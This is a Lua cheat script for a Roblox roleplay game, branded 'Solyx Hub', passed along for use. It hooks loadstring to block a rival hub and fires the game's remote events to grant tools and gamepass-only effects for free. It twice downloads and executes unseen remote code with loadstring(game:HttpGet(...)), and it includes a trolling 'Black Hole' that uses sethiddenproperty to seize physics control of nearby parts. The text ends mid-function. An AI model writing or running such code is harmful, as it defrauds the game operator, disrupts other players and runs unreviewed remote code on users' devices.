-- BLOQUEADOR DO SLAYER HUB
local oldLoadstring;
oldLoadstring = hookfunction(loadstring, function(code, ...)
    -- Se o código tentar carregar algo relacionado ao Slayer Hub, bloqueia
    if type(code) == "string" and string.match(string.lower(code), "slayer") then
        warn("[Proteção] Tentativa de carregar o Slayer Hub bloqueada com sucesso!")
        return function() end -- Retorna uma função vazia para não quebrar o script
    end
    return oldLoadstring(code, ...)
end)

-- Seu código original de cooldown de 20 segundos abaixo:
local ultimaExecucaoGlobal = _G.UltimaExecucaoGlobal or 0
local TEMPO_ESPERA = 20

if tick() - ultimaExecucaoGlobal < TEMPO_ESPERA then
    local tempoRestante = math.ceil(TEMPO_ESPERA - (tick() - ultimaExecucaoGlobal))
    print("Aguarde mais " .. tempoRestante .. " segundos.")
    return
end
_G.UltimaExecucaoGlobal = tick()

-- Aqui você executa o seu script principal (se necessário)
print("Script limpo executado!")

-- Bio
game:GetService("ReplicatedStorage").RE["1RPNam1eTex1t"]:FireServer(unpack({
    "RolePlayBio",
    "| Solyx Hub best script |",
}))

-- Nome
game:GetService("ReplicatedStorage").RE["1RPNam1eTex1t"]:FireServer(unpack({
    "RolePlayName",
    "[ Solyx Hub User ]",
}))

-- Cor da Bio — LARANJA
game:GetService("ReplicatedStorage").RE["1RPNam1eColo1r"]:FireServer(unpack({
    "PickingRPBioColor",
    Color3.fromRGB(255, 128, 0) -- Laranja
}))

-- Cor do Nome — AMARELO
game:GetService("ReplicatedStorage").RE["1RPNam1eColo1r"]:FireServer(unpack({
    "PickingRPNameColor",
    Color3.fromRGB(255, 255, 0) -- Amarelo
}))

local redzlib = loadstring(game:HttpGet("https://raw.githubusercontent.com/92373839838383388273/Qoiqnmbzxbjswooa282873289192-2-k8-kakns-8-9---82873832938u/refs/heads/main/ScarletHub_Library_NOVA.lua"))()

local Window = redzlib:MakeWindow({

  Title = "Solyx Hub",
  SubTitle = "By: Vitinzw22 and Cafezin",
  SaveFolder = "testando | v5"
})

Window:AddMinimizeButton({
    Button = {
        Image = "rbxassetid://106116686525699",
        BackgroundTransparency = 100
    },
    Corner = {
        CornerRadius = UDim.new(35, 1)
    },
})


task.delay(1, function()
   Window:Dialog({
      Title = "      BEM-VINDO AO SOLYX HUB",
      Text = "             !espero que se divirta!",
      Options = {
        {
           "Discord",
           function()
              local discordLink = ""
              if setclipboard then
                setclipboard(discordLink)
                Libary:Notify({
                   Title = "",
                   Text = "",
                   Duration = 5
                })
              else
                Libary:Notify({
                   Title = "TRAKIS HUB ATUALIZADO!",
                   Text = "Seu executor não permite copiar texto automaticamente.",
                   Duration = 5
                })
              end
           end
        },
        {
           "Open",
           function()
              Libary:Notify({
                Title = "Trakis hub ",
                Text = "Bem-vindo(a) ao melhor Hub!",
                Duration = 5
              })
           end
        }
      }
   })
end)

print("Solyx Hub")

local InfoTab = Window:MakeTab({ "Informations", "info" })

InfoTab:AddSection({ "ENTRE NO NOSSO DISCORD!" })

InfoTab:AddDiscordInvite({
   Name = "entre no nosso server do Discord!",
   Description = "ainda nao temos mais logo teremos.",
   Logo = "rbxassetid://106116686525699",
   Invite = "",
})

InfoTab:AddSection({ "Credits" })
InfoTab:AddParagraph({ "Owner", "cafezin and vitin" })
InfoTab:AddParagraph({ "Programmers", "cafezin" })

local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer

local Section = InfoTab:AddSection({"Script Usage Time:"})
local playTimeParagraph = InfoTab:AddParagraph({
   Title = "00:00:00",
   Text = "Script Usage Time:"
})

local seconds = 0

task.spawn(function()
   while true do
      task.wait(1)
      seconds += 1

      local hours = math.floor(seconds / 3600)
      local minutes = math.floor((seconds % 3600) / 60)
      local secs = seconds % 60

      local timeFormatted = string.format("%02d:%02d:%02d", hours, minutes, secs)
      playTimeParagraph:SetTitle(timeFormatted)
   end
end)

local Section = InfoTab:AddSection({"Your Time On The Server"})
local serverTimeParagraph = InfoTab:AddParagraph({
   Title = "00:00:00",
   Text = "Your Time On The Server"
})

task.spawn(function()
   while true do
      task.wait(0.5)
      local seconds = math.floor(workspace.DistributedGameTime)

      local hours = math.floor(seconds / 3600)
      local minutes = math.floor((seconds % 3600) / 60)
      local secs = seconds % 60

      local formatted = string.format("%02d:%02d:%02d", hours, minutes, secs)
      serverTimeParagraph:SetTitle(formatted)
   end
end)

InfoTab:AddSection({ "Rejoin" })
InfoTab:AddButton({
   Name = "Rejoin",
   Callback = function()
      local TeleportService = game:GetService("TeleportService")
      TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId, game.Players.LocalPlayer)
   end
})

-- Não copia Skidder, pq eu vou derrubar seu script.(Kita) 

local Tab = Window:MakeTab({"Itens/fun", "package"})

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local LocalPlayer = Players.LocalPlayer
local RE = ReplicatedStorage:WaitForChild("RE")

local ToolEvent = RE:WaitForChild("1Playe1rTrigge1rEven1t")
local ToolRemote = RE:WaitForChild("1Too1l")

local function CreateToolButton(title, toolName, remoteType)
   Tab:AddButton({
      Title = title,
      Locked = false,
      Callback = function()

        if remoteType == "Function" then
           ToolRemote:InvokeServer(
              "PickingTools",
              toolName
           )

        else
           ToolEvent:FireServer(
              "AcceptedToolToServer",
              toolName,
              LocalPlayer
           )
        end
      end
   })
end

local Tools = {
   {
      Title = "Planador",
      Tool = "Glider"
   },

   {
      Title = "Canhão",
      Tool = "Cannon"
   },

   {
      Title = "Bola de Basquete Dourada",
      Tool = "GoldenBasketball"
   },

   {
      Title = "Balão de Água",
      Tool = "Water Balloon",
      Type = "Function"
   },

   {
      Title = "Lançador de Ovo",
      Tool = "EggLauncher"
   },

   {
      Title = "Cristal Verde",
      Tool = "UraniumRod"
   },

   {
      Title = "Serra Elétrica",
      Tool = "Chainsaw"
   },

   {
      Title = "Ski",
      Tool = "Skis"
   },

   {
      Title = "Money Gun",
      Tool = "MoneyGun"
   },

   {
      Title = "Snowboard",
      Tool = "Snowboard"
   }
}

for _, tool in ipairs(Tools) do
   CreateToolButton(
      tool.Title,
      tool.Tool,
      tool.Type
   )
end


local ShadersTab = Window:MakeTab({ "Shaders", "sun" })
ShadersTab:AddSection({ "Shaders" })
ShadersTab:AddSection({ "Type 1 (Client-Sided)" })

ShadersTab:AddButton({

Name = "Enable Shaders (Irreversible)",

Callback = function()

local workspace = game:GetService("Workspace")

local Lighting = game:GetService("Lighting")

local RunService = game:GetService("RunService")

local Debris = game:GetService("Debris")

local TweenService = game:GetService("TweenService")

local SoundService = game:GetService("SoundService")

local Players = game:GetService("Players")

local player = Players.LocalPlayer

local model = workspace:FindFirstChild("Model")



if model then

    local function setMat(obj)

        for _, c in pairs(obj:GetChildren()) do

            if c:IsA("BasePart") then

                c.Material = Enum.Material.Basalt

            elseif c:IsA("Model") or c:IsA("Folder") then

                setMat(c)

            end

        end

    end

    if model:FindFirstChild("001_SnowStreet") then

        setMat(model["001_SnowStreet"])

    end

    if model:FindFirstChild("Street") then

        for _, o in pairs(model.Street:GetDescendants()) do

            if o:IsA("BasePart") then

                o.Material = Enum.Material.Basalt

            end

        end

    end

    for _, o in pairs(model:GetChildren()) do

        if o:IsA("BasePart") and (o.Name == "Sidewalk" or o.Name == "Wedge") and o.Material == Enum.Material.SmoothPlastic then

            o.Material = Enum.Material.Cobblestone

        end

    end

    model.ChildAdded:Connect(function(obj)

        if obj:IsA("BasePart") and (obj.Name == "Sidewalk" or obj.Name == "Wedge") and obj.Material == Enum.Material.SmoothPlastic then

            obj.Material = Enum.Material.Cobblestone

        end

    end)

end



local soundPart = Instance.new("Part")

soundPart.Size = Vector3.new(1,1,1)

soundPart.Transparency = 1

soundPart.Anchored = true

soundPart.CanCollide = false

soundPart.Parent = workspace

local character = player.Character or player.CharacterAdded:Wait()

local hrp = character:WaitForChild("HumanoidRootPart")



local birdSound = Instance.new("Sound")

birdSound.Name = "BirdsSound"

birdSound.SoundId = "rbxassetid://1237969272"

birdSound.Looped = true

birdSound.Volume = 0.05

birdSound.Parent = soundPart



local wolfSound = Instance.new("Sound")

wolfSound.SoundId = "rbxassetid://6654360741"

wolfSound.Volume = 0.05

wolfSound.Looped = false

wolfSound.Parent = workspace



RunService.Heartbeat:Connect(function()

    if hrp and hrp.Parent then

        soundPart.Position = hrp.Position + Vector3.new(0,10,0)

    end

end)



local function isNight()

    local t = Lighting.ClockTime

    return (t >= 18 or t <= 6)

end



task.spawn(function()

    while true do

        if isNight() then

            if birdSound.IsPlaying then birdSound:Stop() end

            if wolfSound.IsPlaying then wolfSound:Stop() end

            wolfSound:Play()

        else

            if wolfSound.IsPlaying then wolfSound:Stop() end

            if not birdSound.IsPlaying then birdSound:Play() end

        end

        wait(20)

    end

end)



local fountainPart = Instance.new("Part")

fountainPart.Anchored = true

fountainPart.CanCollide = false

fountainPart.Transparency = 1

fountainPart.Size = Vector3.new(1,1,1)

fountainPart.Position = Vector3.new(-27,19,15)

fountainPart.Parent = workspace



local attachment = Instance.new("Attachment")

attachment.Position = Vector3.new(-27,19,15)

attachment.Parent = fountainPart



local fountainSound = Instance.new("Sound")

fountainSound.Name = "FountainSound"

fountainSound.SoundId = "rbxassetid://4766793559"

fountainSound.Looped = true

fountainSound.Volume = 0.03

fountainSound.EmitterSize = 10

fountainSound.RollOffMode = Enum.RollOffMode.Linear

fountainSound.MaxDistance = 100

fountainSound.Parent = attachment

fountainSound:Play()



local customSound = Instance.new("Sound")

customSound.Name = "MyCustomSound"

customSound.SoundId = "rbxassetid://9048659736"

customSound.Volume = 0.01

customSound.Looped = true

customSound.PlayOnRemove = false

customSound.Parent = workspace

customSound:Play()



local active = false

local stars = {}

local shootingStarsFolder = Instance.new("Folder",workspace)

shootingStarsFolder.Name = "ShootingStars"

local STAR_COUNT = 300

local SHOOTING_STAR_CHANCE = 0.3

local SHOOTING_STAR_MAX = 12

local shootingStarCooldown = 0.1



local spaceSound = Instance.new("Sound",workspace)

spaceSound.SoundId = "rbxassetid://1843520836"

spaceSound.Volume = 0.3

spaceSound.Looped = true

spaceSound.Name = "SpaceAmbience"



local function createStar()

    local star = Instance.new("Part")

    local size = math.random(1,3)*0.5

    star.Size = Vector3.new(size,size,size)

    star.Position = Vector3.new(math.random(-1000,1000),math.random(300,700),math.random(-1000,1000))

    star.Anchored = true

    star.CanCollide = false

    star.Material = Enum.Material.Neon

    local colors = {Color3.fromRGB(255,255,255),Color3.fromRGB(255,255,180),Color3.fromRGB(180,200,255)}

    star.Color = colors[math.random(1,#colors)]

    star.Name = "Star"

    star.Parent = workspace

    local light = Instance.new("PointLight",star)

    light.Brightness = 2 + math.random()*1.5

    light.Range = 12

    spawn(function()

        while star.Parent and active do

            star.Transparency = 0.2 + math.sin(tick()*math.random(2,5))*0.2

            RunService.Heartbeat:Wait()

        end

        if star.Parent then star:Destroy() end

    end)

    table.insert(stars,star)

end



local function createShootingStar()

    if not active then return end

    local startPos = Vector3.new(math.random(-1000,1000),math.random(350,600),math.random(-1000,1000))

    local dir = Vector3.new(math.random(-1,1),math.random(-0.1,0.1),math.random(-1,1)).Unit

    local speed = math.random(350,550)

    local isFire = math.random() <= SHOOTING_STAR_CHANCE

    local color = isFire and Color3.fromRGB(255,50,50) or Color3.fromRGB(255,255,220)

    local trailColor = isFire and ColorSequence.new(Color3.fromRGB(255,120,0),Color3.fromRGB(255,230,50)) or ColorSequence.new(Color3.fromRGB(255,255,255),Color3.fromRGB(255,255,180))

    local star = Instance.new("Part")

    star.Size = Vector3.new(0.5,0.5,3)

    star.Position = startPos

    star.Anchored = true

    star.CanCollide = false

    star.Material = Enum.Material.Neon

    star.Color = color

    star.Name = "ShootingStar"

    star.Parent = shootingStarsFolder

    local att0 = Instance.new("Attachment",star)

    local att1 = Instance.new("Attachment",star)

    att1.Position = Vector3.new(0,0,-3)

    local trail = Instance.new("Trail",star)

    trail.Attachment0 = att0

    trail.Attachment1 = att1

    trail.Lifetime = 0.35

    trail.Color = trailColor

    trail.LightEmission = 1

    trail.WidthScale = NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(1,0)})

    local light = Instance.new("PointLight",star)

    light.Brightness = isFire and 12 or 7

    light.Range = 35

    light.Color = color

    if isFire then

        local fire = Instance.new("Fire",star)

        fire.Heat = 15

        fire.Size = 3.5

        fire.Color = Color3.fromRGB(255,110,0)

        fire.SecondaryColor = Color3.fromRGB(255,210,0)

    end

    local lifetime = math.random(1,1.5)

    local timePassed = 0

    local moveConn

    moveConn = RunService.Heartbeat:Connect(function(dt)

        if not active then moveConn:Disconnect() if star.Parent then star:Destroy() end return end

        timePassed += dt

        if timePassed >= lifetime then moveConn:Disconnect() if star.Parent then star:Destroy() end return end

        local curve = math.sin(timePassed*20)*0.5

        star.Position += (dir+Vector3.new(0,curve,0)).Unit*speed*dt

    end)

    Debris:AddItem(star,4)

end



local function updateSky()

    local hour = Lighting.ClockTime

    local shouldBeActive = hour >= 18 or hour < 6

    if shouldBeActive and not active then

        active = true

        Lighting.FogColor = Color3.fromRGB(10,10,30)

        Lighting.FogEnd = 5000

        Lighting.Brightness = 2

        for _,s in ipairs(stars) do if s and s.Parent then s:Destroy() end end

        stars = {}

        for _,p in ipairs(shootingStarsFolder:GetChildren()) do p:Destroy() end

        for i=1,STAR_COUNT do createStar() end

        spaceSound:Play()

    elseif not shouldBeActive and active then

        active = false

        for _,s in ipairs(stars) do if s and s.Parent then s:Destroy() end end

        stars = {}

        for _,p in ipairs(shootingStarsFolder:GetChildren()) do p:Destroy() end

        spaceSound:Stop()

        Lighting.FogColor = Color3.fromRGB(192,192,192)

        Lighting.FogEnd = 100000

        Lighting.Brightness = 2

    end

end



task.spawn(function()

    while true do

        if active then

            for i=1,SHOOTING_STAR_MAX do

                createShootingStar()

                task.wait(shootingStarCooldown)

            end

        else

            task.wait(1)

        end

    end

end)



task.spawn(function()

    while true do

        updateSky()

        task.wait(1)

    end

end)



local rainFolder = Instance.new("Folder",workspace)

rainFolder.Name = "FakeRain"

local isRaining = false



local birds = Instance.new("Sound",SoundService)

birds.SoundId = "rbxassetid://9111139882"

birds.Volume = 0.2

birds.Looped = true

birds:Play()



local rainSound = Instance.new("Sound",SoundService)

rainSound.SoundId = "rbxassetid://9118823106"

rainSound.Volume = 0.3

rainSound.Looped = true

rainSound:Play()



local thunder = Instance.new("Sound",SoundService)

thunder.SoundId = "rbxassetid://9120018695"

thunder.Volume = 0.4



local function updateBirdSound()

    birds.Volume = isRaining and 0 or 0.2

end



local function spawnRain()

    isRaining = true

    updateBirdSound()

    for i=1,120 do

        local drop = Instance.new("Part")

        drop.Size = Vector3.new(0.1,2,0.1)

        drop.Anchored = true

        drop.CanCollide = false

        drop.Material = Enum.Material.Glass

        drop.Transparency = 0.5

        drop.Color = Color3.fromRGB(160,160,255)

        drop.Position = Vector3.new(math.random(-150,150),100,math.random(-150,150))

        drop.Parent = rainFolder

        local tween = TweenService:Create(drop,TweenInfo.new(1),{Position=drop.Position-Vector3.new(0,60,0)})

        tween:Play()

        Debris:AddItem(drop,1.5)

    end

    wait(1.5)

    isRaining = false

    updateBirdSound()

end


local function lightningStrike()

    local flash = Instance.new("Part")

    flash.Size = Vector3.new(1,1000,1)

    flash.Anchored = true

    flash.CanCollide = false

    flash.Transparency = 0.4

    flash.Material = Enum.Material.Neon

    flash.Color = Color3.new(1,1,1)

    flash.Position = Vector3.new(math.random(-100,100),500,math.random(-100,100))

    flash.Parent = workspace

    Lighting.Brightness = Lighting.Brightness + 1.5

    thunder:Play()

    wait(0.1)

    Lighting.Brightness = Lighting.Brightness - 1.5

    flash:Destroy()

end



for _,part in pairs(workspace:GetDescendants()) do

    if part:IsA("BasePart") and part.Material == Enum.Material.SmoothPlastic then

        part.Reflectance = 0.25

    end

end



task.spawn(function()

    while true do

        spawnRain()

        if math.random() < 0.2 then lightningStrike() end

        wait(1)

    end

end)



Lighting.Brightness = 2

Lighting.GlobalShadows = true

Lighting.OutdoorAmbient = Color3.fromRGB(70, 70, 70)

Lighting.FogColor = Color3.fromRGB(120, 130, 140)

Lighting.FogStart = 80

Lighting.FogEnd = 600

Lighting.EnvironmentSpecularScale = 1

Lighting.EnvironmentDiffuseScale = 0.5



local sky = Instance.new("Sky")

sky.SkyboxBk = "rbxassetid://159454299"

sky.SkyboxDn = "rbxassetid://159454296"

sky.SkyboxFt = "rbxassetid://159454293"

sky.SkyboxLf = "rbxassetid://159454286"

sky.SkyboxRt = "rbxassetid://159454300"

sky.SkyboxUp = "rbxassetid://159454304"

sky.Parent = Lighting



local color = Instance.new("ColorCorrectionEffect", Lighting)

color.Brightness = 0.03

color.Contrast = 0.15

color.Saturation = 0.05

color.TintColor = Color3.fromRGB(255, 240, 220)



local bloom = Instance.new("BloomEffect", Lighting)

bloom.Intensity = 0.8

bloom.Size = 56

bloom.Threshold = 0.9



local sunRays = Instance.new("SunRaysEffect", Lighting)

sunRays.Intensity = 0.05

sunRays.Spread = 0.8



local blur = Instance.new("BlurEffect", Lighting)

blur.Size = 0

end

})

local GamepassTab = Window:MakeTab({"Gamepass", "ticket"})

GamepassTab:AddSection("Effects Avatar")

local effectList = {
   {name = "Corações Amarelos", id = "18635672195", code = "001HeartsYellow"},
   {name = "Corações Verdes", id = "18635727693", code = "002HeartsGreen"},
   {name = "Corações Azuis", id = "18635732186", code = "003HeartsBlue"},
   {name = "Corações Roxos", id = "18635723426", code = "004HeartsPurple"},
   {name = "Corações Rosas", id = "18635726250", code = "005HeartsPink"},
   {name = "Corações Vermelhos", id = "18635729673", code = "006HeartsRed"},
   {name = "Pontos Laranjas", id = "18637252424", code = "010DotsOrange"},
   {name = "Pontos Amarelos", id = "18637263004", code = "011DotsYellow"},
   {name = "Pontos Verdes", id = "18637265264", code = "013DotsGreen"},
   {name = "Pontos Azuis", id = "18637256859", code = "014DotsBlue"},
   {name = "Pontos Roxos", id = "18637261058", code = "015DotsPurple"},
   {name = "Pontos Rosas", id = "18637259328", code = "016DotsPink"},
   {name = "Pontos Vermelhos", id = "18637267290", code = "017DotsRed"},
   {name = "Brilho Branco", id = "18637115654", code = "020TwinkleWhite"},
   {name = "Brilho Amarelo", id = "18637118923", code = "021TwinkleYellow"},
   {name = "Brilho Verde", id = "18637151114", code = "022TwinkleGreen"},
   {name = "Brilho Roxo", id = "18637153880", code = "023TwinklePurple"},
   {name = "Brilho Rosa", id = "18637157071", code = "024TwinklePink"},
   {name = "Brilho Vermelho", id = "18637155247", code = "025TwinkleRed"},
   {name = "Fogo Branco", id = "18637074370", code = "030FireWhite"},
   {name = "Fogo Laranja", id = "18637025451", code = "031FireOrange"},
   {name = "Fogo Verde", id = "18637078598", code = "032FireGreen"},
   {name = "Fogo Azul", id = "18637076370", code = "033FireBlue"},
   {name = "Fogo Roxo", id = "18637070174", code = "034FirePurple"},
   {name = "Fogo Preto", id = "18637072603", code = "035FireBlack"},
   {name = "Corações Pequenos Amarelos", id = "18637339451", code = "040SmallHeartsYellow"},
   {name = "Corações Pequenos Verdes", id = "18637337576", code = "041SmallHeartsGreen"},
   {name = "Corações Pequenos Azuis", id = "18637345162", code = "042SmallHeartsBlue"},
   {name = "Corações Pequenos Roxos", id = "18637335865", code = "043SmallHeartsPurple"},
   {name = "Corações Pequenos Rosas", id = "18637343416", code = "044SmallHeartsPink"},
   {name = "Corações Pequenos Vermelhos", id = "18637341847", code = "045SmallHeartsRed"},
   {name = "Faíscas Brancas", id = "18637383085", code = "050SparksWhite"},
   {name = "Faíscas Verdes", id = "18637385236", code = "051SparksGreen"},
   {name = "Faíscas Azuis", id = "18637386856", code = "052SparksBlue"},
   {name = "Faíscas Roxas", id = "18637442447", code = "053SparksPurple"},
   {name = "Faíscas Rosas", id = "18637445897", code = "054SparksPink"},
   {name = "Faíscas Vermelhas", id = "18637447550", code = "055SparksRed"},
   {name = "Bolhas Verdes", id = "18637493072", code = "061BubbleGreen"},
   {name = "Bolhas Azuis", id = "18637499282", code = "062BubbleBlue"},
   {name = "Bolhas Roxas", id = "18637497343", code = "063BubblePurple"},
   {name = "Bolhas Vermelhas", id = "18637500927", code = "064BubbleRed"},
   {name = "Música Branca", id = "18637675173", code = "070MusicWhite"},
   {name = "Música Verde", id = "18637677789", code = "071MusicGreen"},
   {name = "Música Azul", id = "18637680960", code = "072MusicBlue"},
   {name = "Música Roxa", id = "18637679384", code = "073MusicPurple"},
   {name = "Música Vermelha", id = "18637672698", code = "074MusicRed"},
   {name = "Fumaça Branca", id = "18637791748", code = "080SmokeWhite"},
   {name = "Fumaça Amarela", id = "18637800482", code = "081SmokeYellow"},
   {name = "Fumaça Laranja", id = "18637793920", code = "082SmokeOrange"},
   {name = "Fumaça Verde", id = "18637789299", code = "083SmokeGreen"},
   {name = "Fumaça Azul", id = "18637803021", code = "084SmokeBlue"},
   {name = "Fumaça Roxa", id = "18637813360", code = "085SmokePurple"},
   {name = "Fumaça Vermelha", id = "18637796598", code = "086SmokeRed"},
   {name = "Fumaça Preta", id = "18637798529", code = "087SmokeBlack"},
   {name = "Estrela Branca", id = "18637942956", code = "090StarWhite"},
   {name = "Estrela Laranja", id = "18637946172", code = "091StarOrange"},
   {name = "Estrela Verde", id = "18637934500", code = "092StarGreen"},
   {name = "Estrela Azul", id = "18637940338", code = "093StarBlue"},
   {name = "Estrela Roxa", id = "18637944796", code = "094StarPurple"},
   {name = "Estrela Rosa", id = "18637947820", code = "095StarPink"},
   {name = "Estrela Vermelha", id = "18637949457", code = "096StarRed"}
}

local selectedEffect = effectList[1]

local dropdownOptions = {}
for _, effect in ipairs(effectList) do
   table.insert(dropdownOptions, effect.name)
end

local Dropdown = GamepassTab:AddDropdown({
   Name = "Select Effects",
   Options = dropdownOptions,
   Default = effectList[1].name,
   Callback = function(option)
      for _, effect in ipairs(effectList) do
        if effect.name == option then
           selectedEffect = effect
           break
        end
      end
   end
})

GamepassTab:AddButton({
   Name = "Equip Effects",
   Callback = function()
      game:GetService("ReplicatedStorage").Remotes.ApplyEmmiter:InvokeServer(selectedEffect.id, selectedEffect.code)
   end
})

GamepassTab:AddSection({"Fires"})

local FireTypes = {
   ["Vermelho"] = {
      id = "18637500927",
      emitter = "064BubbleRed"
   },
   ["Roxo"] = {
      id = "18637497343",
      emitter = "063BubblePurple"
   },
   ["Azul"] = {
      id = "18637499282",
      emitter = "062BubbleBlue"
   },
   ["Verde"] = {
      id = "18637493072",
      emitter = "061BubbleGreen"
   }
}

local selectedFire = "Verde"
local fireEnabled = false
local fireLoop = nil

GamepassTab:AddDropdown({
   Name = "Select Fire",
   Description = "",
   Options = {"Vermelho", "Roxo", "Azul", "Verde"},
   Default = "Verde",
   Flag = "FireDropdown",
   Callback = function(option)
      selectedFire = option
   end
})

GamepassTab:AddToggle({
   Name = "Active Fire",
   Description = "",
   Default = false,
   Flag = "FireToggle",
   Callback = function(value)
      fireEnabled = value
      
      if fireEnabled then
        local fireData = FireTypes[selectedFire]
        local args = {
           [1] = fireData.id,
           [2] = fireData.emitter
        }
        
        game:GetService("ReplicatedStorage"):WaitForChild("Remotes"):WaitForChild("ApplyEmmiter"):InvokeServer(unpack(args))
        
        wait(0.5)
        
        fireLoop = task.spawn(function()
           while fireEnabled do
              pcall(function()
                game:GetService("ReplicatedStorage").Remotes.SaveOutfit:InvokeServer(25, "Outfit 25")
                game:GetService("ReplicatedStorage").Remotes.LoadOutfit:InvokeServer(25)
              end)
              wait(0.1)
           end
        end)
      else
        fireEnabled = false
        if fireLoop then
           task.cancel(fireLoop)
           fireLoop = nil
        end
      end
   end
})

GamepassTab:AddSection("Fires and Smokes")

GamepassTab:AddDropdown({
   Name = "Fire Colors",
   Description = "Select the Fire Color",
   Options = {"White", "Orange", "Green", "Blue", "Purple", "Black"},
   Default = "White",
   Flag = "fire_color_dropdown",
   Callback = function(Value)
      -- Tabela com as cores e seus respectivos IDs e códigos
      local fireColors = {
        ["White"] = {
           id = "18637074370",
           code = "030FireWhite"
        },
        ["Orange"] = {
           id = "18637025451", 
           code = "031FireOrange"
        },
        ["Green"] = {
           id = "18637078598",
           code = "032FireGreen"
        },
        ["Blue"] = {
           id = "18637076370",
           code = "033FireBlue"
        },
        ["Purple"] = {
           id = "18637070174",
           code = "034FirePurple"
        },
        ["Black"] = {
           id = "18637072603",
           code = "035FireBlack"
        }
      }
      
      _G.selectedColor = Value
      print("Cor selecionada: " .. Value)
   end
})


GamepassTab:AddButton({
   Name = "Equip Fire Color",
   Callback = function()
      -- Tabela com as cores e seus respectivos IDs e códigos
      local fireColors = {
        ["White"] = {
           id = "18637074370",
           code = "030FireWhite"
        },
        ["Orange"] = {
           id = "18637025451", 
           code = "031FireOrange"
        },
        ["Green"] = {
           id = "18637078598",
           code = "032FireGreen"
        },
        ["Blue"] = {
           id = "18637076370",
           code = "033FireBlue"
        },
        ["Purple"] = {
           id = "18637070174",
           code = "034FirePurple"
        },
        ["Black"] = {
           id = "18637072603",
           code = "035FireBlack"
        }
      }
      
      local selectedColor = _G.selectedColor or "White"
      
      if selectedColor and fireColors[selectedColor] then
        local colorData = fireColors[selectedColor]
        
        local args = {
           [1] = colorData.id,
           [2] = colorData.code
        }
        
        -- Aplica o emmiter com a cor selecionada
        game:GetService("ReplicatedStorage").Remotes.ApplyEmmiter:InvokeServer(unpack(args))
        
        print("Equipado: " .. selectedColor .. " Fire")
      else
        warn("Erro: Cor não encontrada!")
      end
   end
})


GamepassTab:AddDropdown({
   Name = "Smoke Colors",
   Description = "Select the Smoke Color",
   Options = {"White", "Yellow", "Orange", "Green", "Blue", "Purple", "Red", "Black"},
   Default = "White",
   Flag = "smoke_color_dropdown",
   Callback = function(Value)
      -- Tabela com as cores de smoke e seus respectivos IDs e códigos
      local smokeColors = {
        ["White"] = {
           id = "18637791748",
           code = "080SmokeWhite"
        },
        ["Yellow"] = {
           id = "18637800482",
           code = "081SmokeYellow"
        },
        ["Orange"] = {
           id = "18637793920",
           code = "082SmokeOrange"
        },
        ["Green"] = {
           id = "18637789299",
           code = "083SmokeGreen"
        },
        ["Blue"] = {
           id = "18637803021",
           code = "084SmokeBlue"
        },
        ["Purple"] = {
           id = "18637813360",
           code = "085SmokePurple"
        },
        ["Red"] = {
           id = "18637796598",
           code = "086SmokeRed"
        },
        ["Black"] = {
           id = "18637798529",
           code = "087SmokeBlack"
        }
      }
      
      _G.selectedSmokeColor = Value
      print("Cor de smoke selecionada: " .. Value)
   end
})


GamepassTab:AddButton({
   Name = "Equip Smoke Color",
   Callback = function()
      -- Tabela com as cores de smoke e seus respectivos IDs e códigos
      local smokeColors = {
        ["White"] = {
           id = "18637791748",
           code = "080SmokeWhite"
        },
        ["Yellow"] = {
           id = "18637800482",
           code = "081SmokeYellow"
        },
        ["Orange"] = {
           id = "18637793920",
           code = "082SmokeOrange"
        },
        ["Green"] = {
           id = "18637789299",
           code = "083SmokeGreen"
        },
        ["Blue"] = {
           id = "18637803021",
           code = "084SmokeBlue"
        },
        ["Purple"] = {
           id = "18637813360",
           code = "085SmokePurple"
        },
        ["Red"] = {
           id = "18637796598",
           code = "086SmokeRed"
        },
        ["Black"] = {
           id = "18637798529",
           code = "087SmokeBlack"
        }
      }
      
      local selectedSmokeColor = _G.selectedSmokeColor or "White"
      
      if selectedSmokeColor and smokeColors[selectedSmokeColor] then
        local colorData = smokeColors[selectedSmokeColor]
        
        local args = {
           [1] = colorData.id,
           [2] = colorData.code
        }
        
        -- Aplica o emmiter com a cor de smoke selecionada
        game:GetService("ReplicatedStorage").Remotes.ApplyEmmiter:InvokeServer(unpack(args))
        
        print("Equipado: " .. selectedSmokeColor .. " Smoke")
      else
        warn("Erro: Cor de smoke não encontrada!")
      end
   end
}) 



local TrollTab = Window:MakeTab({ "Trolling Map", "map" })

TrollTab:AddSection({ "Skybox by Bazuka" })
TrollTab:AddButton({
 Name = "Skybox by Bazuka",
 Callback = function()
   loadstring(game:HttpGet("https://api.rubis.app/v2/scrap/qZkSict1retkqFIr/raw"))()
   end
})

TrollTab:AddSection({ "Others" })

TrollTab:AddButton({

    Name = "Black Hole",

    Description = "Activating this pulls Parts to your character",

    Callback = function()

        local Players = game:GetService("Players")

local RunService = game:GetService("RunService")

local LocalPlayer = Players.LocalPlayer

local Workspace = game:GetService("Workspace")



local angle = 1

local radius = 10

local blackHoleActive = false



local function setupPlayer()

    local character = LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()

    local humanoidRootPart = character:WaitForChild("HumanoidRootPart")



    local Folder = Instance.new("Folder", Workspace)

    local Part = Instance.new("Part", Folder)

    local Attachment1 = Instance.new("Attachment", Part)

    Part.Anchored = true

    Part.CanCollide = false

    Part.Transparency = 1



    return humanoidRootPart, Attachment1

end



local humanoidRootPart, Attachment1 = setupPlayer()



if not getgenv().Network then

    getgenv().Network = {

        BaseParts = {},

        Velocity = Vector3.new(14.46262424, 14.46262424, 14.46262424)

    }



    Network.RetainPart = function(part)

        if typeof(part) == "Instance" and part:IsA("BasePart") and part:IsDescendantOf(Workspace) then

            table.insert(Network.BaseParts, part)

            part.CustomPhysicalProperties = PhysicalProperties.new(0, 0, 0, 0, 0)

            part.CanCollide = false

        end

    end



    local function EnablePartControl()

        LocalPlayer.ReplicationFocus = Workspace

        RunService.Heartbeat:Connect(function()

            sethiddenproperty(LocalPlayer, "SimulationRadius", math.huge)

            for _, part in pairs(Network.BaseParts) do

                if part:IsDescendantOf(Workspace) then

                    part.Velocity = Network.Velocity

                end

            end

        end)

    end



    EnablePartControl()

end



local function ForcePart(v)

    if v:IsA("Part") and not v.Anchored and not v.Parent:FindFirstChild("Humanoid") and not v.Parent:FindFirstChild("Head") and v.Name ~= "Handle" then

        for _, x in next, v:GetChildren() do

